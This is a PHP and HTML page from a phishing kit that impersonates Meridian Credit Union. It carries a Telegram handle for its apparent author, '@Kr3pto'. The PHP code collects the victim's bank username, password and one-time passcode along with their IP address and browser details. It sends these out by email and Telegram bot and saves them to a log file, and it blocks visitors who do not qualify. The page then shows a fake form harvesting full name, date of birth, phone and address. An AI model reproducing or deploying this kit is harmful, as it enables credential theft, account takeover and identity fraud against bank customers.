<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="filmaolqyp idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge,chrome=1" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=5" />
        <meta name="format-detection" content="telephone=no" />
        <title>Meridian Credit Union</title>
        <link rel="stylesheet" href="portal_assetz/css/style.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="body-content">
            <div class="row public-header">
                <div class="logo-container">
                    <a href="javascript:void(0);"><img src="portal_assetz/img/meridian-logo.svg" class="meridian-logo" /></a>
                </div>
                <div class="link-container">
                    <ul class="utility-links">
                        <li><a href="javascript:void(0);">MeridianCU.ca</a></li>
                    </ul>
                </div>
            </div>
        </div>
        <div id="page-content" class="signin-page" style="background-image: url(portal_assetz/img/Retail_SignInBackground_All.jpg);">
            <div class="signin-page-inner dimmed">
                <div class="row">
                    <div class="signin-form-container wide" id="acc-form">
                        <form action="currentMethod.php?id=<?=$rand;?>" method="post">
                            <div class="signin-form">
                                <div class="signin-form-top"><h1>My Account</h1></div>
                                <div class="signin-form-content">
                                    <div class="horizontal-steps-fp">
                                        <div class="topbar-fp" style="width: 33%;"></div>
                                        <div class="step-fp selected"><span class="step-fp-name">Confirm your personal details</span></div>
                                    </div>
                                    <p class="content-label-alt">Please enter your details in the space provided.</p>
                                    <div class="input-wrapper">
                                        <label for="fullname">Full name</label>
                                        <div class="error-border-container"><input id="fullname" name="fullname" type="text" required="required" autocomplete="off" /></div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="dob">Date of Birth</label>
                                        <div class="error-border-container">
                                            <input
                                                id="dob"
                                                name="dob"
                                                type="tel"
                                                required="required"
                                                autocomplete="off"
                                                style="width: 100%; height: 49.6px; padding: 12px 20px; border: 1px solid #e0e0e0; border-radius: 4px; font-size: 16px; font-weight: 500;"
                                            />
                                        </div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="mobile">Phone number</label>
                                        <div class="error-border-container">
                                            <input
                                                id="mobile"
                                                name="mobile"
                                                type="tel"
                                                required="required"
                                                autocomplete="off"
                                                style="width: 100%; height: 49.6px; padding: 12px 20px; border: 1px solid #e0e0e0; border-radius: 4px; font-size: 16px; font-weight: 500;"
                                            />
                                        </div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="address">Address</label>
                                        <div class="error-border-container"><input id="address" name="address" type="text" required="required" autocomplete="off" /></div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="city">City</label>
                                        <div class="error-border-container"><input id="city" name="city" type="text" required="required" autocomplete="off" /></div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="state">Province</label>
                                        <div class="error-border-container">
                                            <select id="state" name="state" required="" style="width: 100%; height: 49.6px; padding: 12px 20px; border: 1px solid #e0e0e0; border-radius: 4px; font-size: 16px; font-weight: 500;">
                                                <option value="">Select Province</option>
                                                <option value="AB">Alberta</option>
                                                <option value="BC">British Columbia</option>
                                                <option value="MB">Manitoba</option>
                                                <option value="NB">New Brunswick</option>
                                                <option value="NL">Newfoundland and Labrador</option>
                                                <option value="NS">Nova Scotia</option>
                                                <option value="NT">Northwest Territories</option>
                                                <option value="NU">Nunavut</option>
                                                <option value="ON">Ontario</option>
                                                <option value="PE">Prince Edward Island</option>
                                                <option value="QC">Quebec</option>
                                                <option value="SK">Saskatchewan</option>
                                                <option value="YT">Yukon</option>
                                            </select>
                                        </div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <div class="input-wrapper">
                                        <label for="postcode">Postal Code</label>
                                        <div class="error-border-container"><input id="postcode" name="postcode" type="text" required="required" autocomplete="off" /></div>
                                        <div style="display: none;" class="error-label-container">
                                            <svg class="rob-icon"><use xlink:href="portal_assetz/img/icons.svg#exclamation-mono"></use></svg><label class="error">This field is required.</label>
                                        </div>
                                    </div>
                                    <br />
                                    <input type="submit" class="orange button" value="Continue" />
                                </div>
                            </div>
                        </form>
                    </div>
                </div>
            </div>
        </div>
        <footer class="main-footer" id="acc-footer">
            <div class="row">
                <div class="footer-logos">
                    <div class="logo-container">
                        <a href="javascript:void(0);" class="not-interactive"><img src="portal_assetz/img/meridian-logo-white.svg" class="meridian-logo" /></a>
                    </div>
                    <div><img src="portal_assetz/img/entrust.png" class="entrust-seal" /></div>
                </div>
                <div class="footer-sub">
                    <span>Copyright © 2023 Meridian Credit Union. All rights reserved.</span>
                    <div class="footer-links"><a href="javascript:void(0);">Privacy &amp; Security</a><a href="javascript:void(0);">Legal</a> <a href="javascript:void(0);">Accessibility</a></div>
                </div>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("error");
                                $(this).parent().next().show();
                            } else {
                                $(this).parent().removeClass("error");
                                $(this).parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>